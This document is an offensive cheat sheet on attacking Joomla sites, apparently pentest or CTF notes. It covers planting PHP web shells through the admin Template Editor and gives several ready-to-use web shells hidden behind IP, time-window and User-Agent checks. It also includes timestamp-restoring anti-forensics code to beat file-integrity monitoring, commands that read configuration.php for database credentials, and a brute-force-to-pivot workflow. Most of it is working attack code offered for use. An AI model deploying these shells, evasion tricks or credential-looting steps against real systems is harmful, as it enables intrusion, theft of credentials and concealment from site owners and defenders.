
***

# ☠️ Joomla Exploitation & Post-Exploitation Cheat Sheet

---

> [!danger] 🚫 The "PUT" Request Myth
> **Do not use `curl -X PUT` to upload web shells to Joomla.** 
> Joomla's routing and modern web servers (Apache/Nginx) block raw `PUT` requests to the webroot. Template injection must be done via the **authenticated Administrator UI** (Template Editor) or via automated exploit scripts (like Metasploit) that handle the UI interaction and CSRF tokens.

---

> [!success] 🩸 Phase 1: Gaining RCE (The "Inside Job")
> Once you have `admin` credentials, you don't need a CVE. You use the built-in Template Editor.
> 
> **The Manual UI Method:**
> 1. Log into `/administrator/`.
> 2. Go to **System > Site Templates** (or Extensions > Templates).
> 3. Select an **inactive** template (e.g., *Beez3* or *Protostar* if not active) to avoid breaking the live site.
> 4. Open `error.php` or `index.php`.
> 5. Inject your PHP web shell and click **Save**.
> 6. Trigger it: `http://target.com/templates/inactive_template/error.php?cmd=id`

---

> [!tip] 🥷 Phase 2: Stealth & Evasion (OPSEC Web Shells)
> Don't just drop a basic `system($_GET['cmd']);` shell. Use conditional shells to hide from Blue Team log analysis.
> 
> **1. IP-Restricted Shell (Only works for your IP)**
> ```php
> <?php
> $allowed_ips = ['10.10.14.15', '192.168.1.100'];
> if (in_array($_SERVER['REMOTE_ADDR'], $allowed_ips) && isset($_GET['debug'])) {
>     system($_GET['debug']);
> }
> ?>
> ```
> 
> **2. Time-Bomb Shell (Only active during your pentest window)**
> ```php
> <?php
> // Only active between 9 AM and 5 PM
> if (date('H') >= 9 && date('H') <= 17 && isset($_GET['maint'])) {
>     system($_GET['maint']);
> }
> ?>
> ```
> 
> **3. User-Agent Trigger (Hidden in plain sight)**
> ```php
> <?php
> if ($_SERVER['HTTP_USER_AGENT'] === 'Mozilla/5.0 (HTB Assessment)' && isset($_GET['exec'])) {
>     shell_exec($_GET['exec']);
> }
> ?>
> // Trigger via: curl -A "Mozilla/5.0 (HTB Assessment)" "http://target.com/error.php?exec=whoami"
> ```

---

> [!info] 🕵️ Phase 3: Anti-Forensics & Cleanup
> When modifying files, cover your tracks so file integrity monitoring (FIM) doesn't flag the timestamp change.
> 
> **Preserve Original Timestamps:**
> ```php
> <?php
> $original_time = filemtime(__FILE__);
> 
> // ... Perform malicious actions / drop shell ...
> 
> // Restore the original modification time
> touch(__FILE__, $original_time);
> ?>
> ```

---

> [!warning] 🛠️ Troubleshooting Joomla Quirks
> 
> **1. The "Call to a member function format() on null" Error**
> If the admin dashboard crashes with this PHP error after login, it's a known bug with the PHP Version Check plugin on older Joomla versions.
> *Fix via Web Shell:*
> ```bash
> # Disable the plugin directly in the database
> mysql -u joomla_user -p'password' joomla_db -e "UPDATE jos_extensions SET enabled = 0 WHERE name = 'plg_quickicon_phpversioncheck';"
> ```
> 
> **2. "Template File Not Writable"**
> If the UI blocks you from saving the template, the directory permissions are locked down.
> *Fix via Web Shell (if you have another vector):*
> ```bash
> chmod 777 /var/www/html/templates/protostar/error.php
> ```

---

> [!success] 💎 Phase 4: Looting the Server
> Once your shell is active, immediately grab the database credentials to pivot to the database or other internal apps.
> 
> **Extracting `configuration.php`:**
> ```bash
> curl "http://target.com/templates/protostar/error.php?cmd=cat+configuration.php"
> ```
> *Look for:* `$user`, `$password`, `$db`, and `$host`. These credentials can often be reused for SSH, phpMyAdmin, or other internal databases!

---

# 🧠 Mental Model

> [!quote] 🎯 Think Like This
> 
> ```text
> Brute Force Admin ➔ Template Editor ➔ Inject Stealth Shell ➔ Loot configuration.php ➔ Pivot
> ```
> 
> **The Professional Workflow:**
> 1. **Auth:** Get `admin` creds via brute force or default passwords.
> 2. **Inject:** Edit an *inactive* template's `error.php`.
> 3. **Hide:** Wrap the payload in an IP-check or User-Agent check.
> 4. **Loot:** Read `configuration.php` for DB creds.
> 5. **Pivot:** Use DB creds to attack phpMyAdmin or SSH.
> 6. **Clean:** Delete the shell, restore the original `error.php` code.

***

